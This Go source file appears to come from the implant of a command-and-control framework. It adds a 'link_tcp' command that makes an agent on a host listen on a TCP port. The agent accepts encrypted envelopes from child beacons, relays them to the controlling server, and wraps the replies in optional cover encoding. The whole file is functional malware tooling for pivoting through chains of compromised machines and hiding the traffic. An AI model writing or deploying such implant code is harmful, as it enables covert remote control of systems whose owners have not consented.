package implant

import (
	"encoding/json"
	"fmt"
	"net"
	"strconv"
	"strings"
	"sync/atomic"
	"time"

	"rangoon/internal/protocol"
	"rangoon/internal/transport/tcpframe"
)

func (a *agent) linkTCPCommand(args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("link_tcp requires a running agent")
	}
	if len(args) >= 1 && strings.EqualFold(args[0], "stop") {
		if len(args) != 2 {
			return "", fmt.Errorf("link_tcp stop: want <port>")
		}
		return a.stopLinkTCP(args[1])
	}
	if len(args) != 1 && len(args) != 2 {
		return "", fmt.Errorf("link_tcp: want <port> or <bind-host> <port>")
	}
	host := "0.0.0.0"
	port := args[0]
	if len(args) == 2 {
		host = args[0]
		port = args[1]
	}
	return a.startLinkTCP(host, port)
}

func (a *agent) startLinkTCP(host, port string) (string, error) {
	port = strings.TrimPrefix(strings.TrimSpace(port), ":")
	if _, err := strconv.Atoi(port); err != nil || port == "" {
		return "", fmt.Errorf("link_tcp: bad port %q", port)
	}
	if host == "" {
		host = "0.0.0.0"
	}
	addr := net.JoinHostPort(host, port)

	a.mu.Lock()
	if a.linkTCP == nil {
		a.linkTCP = make(map[string]net.Listener)
	}
	if existing := a.linkTCP[port]; existing != nil {
		a.mu.Unlock()
		return "", fmt.Errorf("link_tcp: port %s is already listening", port)
	}
	a.mu.Unlock()

	listener, err := net.Listen("tcp", addr)
	if err != nil {
		return "", err
	}

	a.mu.Lock()
	if existing := a.linkTCP[port]; existing != nil {
		a.mu.Unlock()
		_ = listener.Close()
		return "", fmt.Errorf("link_tcp: port %s is already listening", port)
	}
	a.linkTCP[port] = listener
	a.mu.Unlock()

	go a.acceptLinkTCP(port, listener)
	return fmt.Sprintf("link_tcp listening on %s; generate child with --type=tcp-beacon --url=tcp://<parent-host>:%s", listener.Addr().String(), port), nil
}

func (a *agent) stopLinkTCP(port string) (string, error) {
	port = strings.TrimPrefix(strings.TrimSpace(port), ":")
	a.mu.Lock()
	listener := a.linkTCP[port]
	if listener != nil {
		delete(a.linkTCP, port)
	}
	a.mu.Unlock()
	if listener == nil {
		return "", fmt.Errorf("link_tcp: port %s is not listening", port)
	}
	if err := listener.Close(); err != nil {
		return "", err
	}
	return "link_tcp stopped on port " + port, nil
}

func (a *agent) acceptLinkTCP(port string, listener net.Listener) {
	defer func() {
		a.mu.Lock()
		if a.linkTCP[port] == listener {
			delete(a.linkTCP, port)
		}
		a.mu.Unlock()
		_ = listener.Close()
	}()

	for {
		conn, err := listener.Accept()
		if err != nil {
			return
		}
		go a.handleLinkTCPConn(conn)
	}
}

func (a *agent) handleLinkTCPConn(conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))

	payload, err := tcpframe.Read(conn)
	if err != nil {
		return
	}
	env, wasCover, err := protocol.UnwrapEnvelope(payload)
	if err != nil {
		_ = writeLinkTCPEnvelope(conn, &protocol.Envelope{Type: "error", Err: "bad linked request"}, false)
		return
	}
	resp, err := a.forwardLinkTCPEnvelope(env)
	if err != nil {
		_ = writeLinkTCPEnvelope(conn, &protocol.Envelope{Type: "error", Err: err.Error()}, wasCover)
		return
	}
	if resp == nil {
		resp = &protocol.Envelope{Type: "error", Err: "empty linked response"}
	}
	_ = writeLinkTCPEnvelope(conn, resp, wasCover)
}

func (a *agent) forwardLinkTCPEnvelope(env *protocol.Envelope) (*protocol.Envelope, error) {
	id := strconv.FormatUint(atomic.AddUint64(&a.linkSeq, 1), 10)
	reply, err := a.encrypted(protocol.Inner{
		Type: "link_tcp",
		Links: []protocol.LinkEnvelope{
			{ID: id, Envelope: env},
		},
	})
	if err != nil {
		return nil, err
	}
	if reply == nil {
		return nil, fmt.Errorf("empty server response")
	}
	for _, link := range reply.Links {
		if link.ID != id {
			continue
		}
		if link.Err != "" {
			return nil, fmt.Errorf("%s", link.Err)
		}
		return link.Envelope, nil
	}
	return nil, fmt.Errorf("missing linked response")
}

func writeLinkTCPEnvelope(conn net.Conn, env *protocol.Envelope, wasCover bool) error {
	var body []byte
	if wasCover {
		if wrapped, err := protocol.WrapEnvelope(env); err == nil {
			body = wrapped
		}
	}
	if body == nil {
		body, _ = json.Marshal(env)
	}
	return tcpframe.Write(conn, body)
}
